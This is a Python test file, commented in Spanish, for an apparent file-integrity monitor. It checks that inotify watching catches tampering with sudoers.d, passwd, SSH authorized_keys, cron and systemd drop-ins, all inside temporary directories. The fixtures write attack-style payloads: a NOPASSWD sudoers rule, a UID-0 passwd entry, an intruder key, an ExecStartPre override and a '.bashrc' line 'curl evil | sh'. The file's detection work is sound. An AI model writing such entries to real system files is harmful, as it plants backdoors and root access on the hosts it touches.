"""M5 · inotify real (solo Linux): lo que `events` promete, con ficheros de verdad en un directorio temporal.

Corre con:  python -m unittest discover -s tests   (en macOS se saltan; en CI y en Docker corren)
"""
import os

os.environ["ARX_LANG"] = "es"

import shutil
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import events, integrity  # noqa: E402

LINUX = events.available()["inotify"]


@unittest.skipUnless(LINUX, "inotify solo existe en Linux")
class RealInotify(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        self.got: list[tuple[float, str]] = []
        self.cv = threading.Condition()

    def _on(self, reason):
        with self.cv:
            self.got.append((time.monotonic(), reason))
            self.cv.notify_all()

    def _start(self, spec):
        h = events.start(self._on, sources={"inotify": True, "dpkg": False, "sdbus": False}, spec=spec)
        self.addCleanup(events.stop, h)
        return h

    def _wait(self, n=1, timeout=3.0):
        end = time.monotonic() + timeout
        with self.cv:
            while len(self.got) < n and time.monotonic() < end:
                self.cv.wait(end - time.monotonic())
        return list(self.got)

    def _write(self, path, text="x\n"):
        with open(path, "w") as f:
            f.write(text)

    def test_a_change_in_a_config_dir_is_noticed_within_the_budget(self):
        conf = os.path.join(self.d, "sudoers.d")
        os.mkdir(conf)
        h = self._start({conf: None})
        self.assertTrue(events.status(h)["healthy"], events.status(h))
        t0 = time.monotonic()
        self._write(os.path.join(conf, "evil"), "x ALL=(ALL) NOPASSWD: ALL\n")
        got = self._wait()
        self.assertTrue(got, "un fichero nuevo en sudoers.d no avisó")
        self.assertLessEqual(got[0][0] - t0, events.LATENCY_BUDGET_S)
        self.assertIn(os.path.join(conf, "evil"), got[0][1])

    def test_in_a_shared_dir_only_the_watched_names_count(self):
        self._start({self.d: frozenset({"passwd"})})
        self._write(os.path.join(self.d, "adjtime"))  # /etc se toca sin parar: eso no despierta a nadie
        time.sleep(0.6)
        self.assertEqual(self.got, [])
        self._write(os.path.join(self.d, "passwd"), "evil:x:0:0::/:/bin/sh\n")
        self.assertTrue(self._wait(), "cambiar un nombre vigilado no avisó")

    def test_a_ssh_dir_that_appears_later_is_watched_from_then_on(self):
        home = os.path.join(self.d, "home", "ana")
        os.makedirs(home)
        ssh = os.path.join(home, ".ssh")
        self._start({ssh: frozenset({"authorized_keys"})})
        os.mkdir(ssh)
        self.assertTrue(self._wait(1), "nacer ~/.ssh no avisó")
        time.sleep(0.4)
        n = len(self.got)
        self._write(os.path.join(ssh, "authorized_keys"), "ssh-ed25519 AAAA intruso\n")
        self.assertGreater(len(self._wait(n + 1)), n, "la llave nueva en un ~/.ssh recién creado no avisó")

    def test_a_burst_is_one_notice(self):
        conf = os.path.join(self.d, "cron.d")
        os.mkdir(conf)
        self._start({conf: None})
        for i in range(200):
            self._write(os.path.join(conf, f"job{i}"))
        time.sleep(1.0)
        self.assertGreaterEqual(len(self.got), 1)
        self.assertLessEqual(len(self.got), 3, "una ráfaga debe llegar como uno o pocos avisos")

    def test_a_new_systemd_dropin_dir_is_watched_after_a_rescan(self):
        unit_dir = os.path.join(self.d, "systemd", "system")
        os.makedirs(unit_dir)
        with mock.patch.object(events, "_WHOLE", ()), \
                mock.patch.object(integrity, "_SYSTEMD_DIRS", (unit_dir,)), \
                mock.patch.object(integrity, "_GENERATOR_DIRS", ()), \
                mock.patch.object(integrity, "groups", return_value={}), \
                mock.patch.object(events, "DPKG_DIR", os.path.join(self.d, "no-dpkg")):
            h = events.start(self._on, sources={"inotify": True, "dpkg": False, "sdbus": False})
            self.addCleanup(events.stop, h)
            dropin = os.path.join(unit_dir, "ssh.service.d")
            os.mkdir(dropin)
            self.assertTrue(self._wait(1))
            time.sleep(0.4)
            n = len(self.got)
            self._write(os.path.join(dropin, "override.conf"), "[Service]\nExecStartPre=/tmp/x\n")
            self.assertGreater(len(self._wait(n + 1)), n, "el drop-in dentro de un *.d nuevo no avisó")

    def test_a_dropin_written_with_its_new_dir_is_not_lost(self):
        """Lab de Q: `mkdir x.d && echo … > x.d/override.conf` gana la carrera a la vigilancia nueva. Al armarla, lo que
        el directorio ya trae se avisa: el drop-in llega en el mismo aviso o en el siguiente, no al barrido de 30 s."""
        unit_dir = os.path.join(self.d, "systemd", "system")
        os.makedirs(unit_dir)
        with mock.patch.object(events, "_WHOLE", ()), \
                mock.patch.object(integrity, "_SYSTEMD_DIRS", (unit_dir,)), \
                mock.patch.object(integrity, "_GENERATOR_DIRS", ()), \
                mock.patch.object(integrity, "groups", return_value={}), \
                mock.patch.object(events, "DPKG_DIR", os.path.join(self.d, "no-dpkg")):
            h = events.start(self._on, sources={"inotify": True, "dpkg": False, "sdbus": False})
            self.addCleanup(events.stop, h)
            dropin = os.path.join(unit_dir, "cron.service.d")
            os.mkdir(dropin)
            self._write(os.path.join(dropin, "override.conf"), "[Service]\nExecStartPre=/tmp/x\n")
            end = time.monotonic() + 3
            while time.monotonic() < end and not any("override.conf" in r for _, r in self.got):
                time.sleep(0.05)
            self.assertTrue(any("override.conf" in r for _, r in self.got), self.got)

    def test_a_write_through_a_hardlink_elsewhere_is_noticed(self):
        """RV de Q: `ln /etc/passwd /var/tmp/p` y escribir por /var/tmp/p no avisa a /etc. Por inodo, sí."""
        etc, tmp = os.path.join(self.d, "etc"), os.path.join(self.d, "vartmp")
        os.mkdir(etc), os.mkdir(tmp)
        passwd = os.path.join(etc, "passwd")
        self._write(passwd, "root:x:0:0::/root:/bin/sh\n")
        self._start_files({etc: frozenset({"passwd"})}, [passwd])
        link = os.path.join(tmp, "p")
        os.link(passwd, link)
        time.sleep(0.5)
        n = len(self.got)
        with open(link, "a") as f:
            f.write("evil:x:0:0::/:/bin/sh\n")
        got = self._wait(n + 1)
        self.assertGreater(len(got), n, "escribir por un enlace duro no avisó")
        self.assertIn(passwd, got[-1][1])

    def _start_files(self, spec, files):
        h = events.start(self._on, sources={"inotify": True, "dpkg": False, "sdbus": False}, spec=spec, files=files)
        self.addCleanup(events.stop, h)
        return h

    def test_a_symlinked_dir_is_watched_through_its_link(self):
        """W9 (Rocky en Lima): /home/u era un enlace a u.guest y su fallo dejaba toda la vigilancia «no sana»."""
        real = os.path.join(self.d, "u.guest")
        os.mkdir(real)
        link = os.path.join(self.d, "u")
        os.symlink("u.guest", link)
        h = self._start({link: frozenset({".bashrc"})})
        self.assertTrue(events.status(h)["healthy"], events.status(h))
        self._write(os.path.join(real, ".bashrc"), "curl evil | sh\n")
        got = self._wait()
        self.assertTrue(got and ".bashrc" in got[0][1], got)
        # cambia de destino: `check` lo ve y rearma sobre el nuevo
        other = os.path.join(self.d, "u.other")
        os.mkdir(other)
        os.unlink(link)
        os.symlink("u.other", link)
        healthy, why = events.check(h)
        self.assertEqual(why, [f"changed-under:{link}"])
        self.assertTrue(events.status(h)["healthy"], events.status(h))

    def test_stop_releases_everything(self):
        conf = os.path.join(self.d, "c")
        os.mkdir(conf)
        h = self._start({conf: None})
        thread = h.thread
        events.stop(h)
        self.assertFalse(thread.is_alive())
        self.assertIsNone(h.fd)
        self._write(os.path.join(conf, "late"))
        time.sleep(0.5)
        self.assertEqual(self.got, [])


class Overflow(unittest.TestCase):
    def test_an_overflow_asks_for_a_sweep_and_a_rescan(self):
        w = events._Watcher(lambda r: None, {"inotify": False, "dpkg": False}, {})
        self.addCleanup(w.stop)
        r, wr = os.pipe()
        os.write(wr, events._EVENT.pack(-1, events.IN_Q_OVERFLOW, 0, 0))
        w.fd = r
        try:
            reasons, rescan = w._read()
        finally:
            os.close(r), os.close(wr)
            w.fd = None
        self.assertEqual(reasons, ["overflow"])
        self.assertTrue(rescan, "un *.d nacido durante el desbordamiento debe tener su vigilancia")


class DpkgHold(unittest.TestCase):
    """Mientras dpkg trabaja, los avisos esperan a que calle (DPKG_QUIET_S), nunca más de DPKG_HOLD_MAX_S."""

    def _w(self, last_dpkg):
        w = events._Watcher(lambda r: None, {"inotify": False, "dpkg": False}, {})
        self.addCleanup(w.stop)
        w.last_dpkg = last_dpkg
        return w

    def test_without_dpkg_only_the_burst_is_joined(self):
        self.assertAlmostEqual(self._w(None)._due(100.0), 100.0 + events.COALESCE_S)

    def test_while_dpkg_works_the_notice_waits_until_it_is_quiet(self):
        self.assertAlmostEqual(self._w(103.0)._due(100.0), 103.0 + events.DPKG_QUIET_S)

    def test_a_long_transaction_cannot_hold_a_change_forever(self):
        self.assertAlmostEqual(self._w(160.0)._due(100.0), 100.0 + events.DPKG_HOLD_MAX_S)


class SpecFromIntegrity(unittest.TestCase):
    def test_shared_dirs_filter_by_name_and_config_dirs_take_everything(self):
        groups = {"sudoers": ["/etc/sudoers"], "passwd": ["/etc/passwd"], "sudoers_d": ["/etc/sudoers.d/a"],
                  "authorized_keys_root": ["/root/.ssh/authorized_keys"]}
        with mock.patch.object(integrity, "groups", return_value=groups), \
                mock.patch.object(integrity, "_SYSTEMD_DIRS", ()), mock.patch.object(integrity, "_GENERATOR_DIRS", ()):
            spec = events.watch_spec(include_dpkg=False)
        self.assertEqual(spec["/etc"], frozenset({"sudoers", "passwd"}))
        self.assertIsNone(spec["/etc/sudoers.d"])
        self.assertIn("authorized_keys2", spec["/root/.ssh"])


class GuardWake(unittest.TestCase):
    """El bucle de guard: un evento adelanta el barrido, sin bajar de MIN_GAP_S entre dos barridos."""

    def setUp(self):
        from arx.modules import guard
        self.g = guard
        for left in (guard._wake, guard._woken, guard._deferred, guard._wake_last):   # lo que otra prueba dejara, y lo de aquí
            left.clear()
            self.addCleanup(left.clear)

    def test_an_event_wakes_the_loop_early(self):
        start = time.monotonic() - 5  # el barrido anterior empezó hace rato
        threading.Timer(0.2, self.g._wakeup, args=("integrity:/etc/sudoers.d/evil",)).start()
        t0 = time.monotonic()
        why = self.g._wait(30, start)
        self.assertLess(time.monotonic() - t0, 2)
        self.assertEqual(why, ["integrity:/etc/sudoers.d/evil"])

    def test_an_event_during_the_sweep_runs_the_next_one_but_not_before_the_gap(self):
        self.g._wakeup("integrity:/etc/crontab")  # llegó mientras se barría
        t0 = time.monotonic()
        self.g._wait(30, t0)  # el barrido acaba de empezar: espera lo que falte hasta MIN_GAP_S
        self.assertGreaterEqual(time.monotonic() - t0, self.g.MIN_GAP_S - 0.05)
        self.assertLess(time.monotonic() - t0, self.g.MIN_GAP_S + 1)
        self.assertLessEqual(self.g.MIN_GAP_S + 1, 5, "con el hueco, un evento sigue dentro del presupuesto")

    def test_without_events_it_waits_the_interval(self):
        t0 = time.monotonic()
        self.assertEqual(self.g._wait(0.3, t0 - 5), [])
        self.assertGreaterEqual(time.monotonic() - t0, 0.29)


if __name__ == "__main__":
    unittest.main()
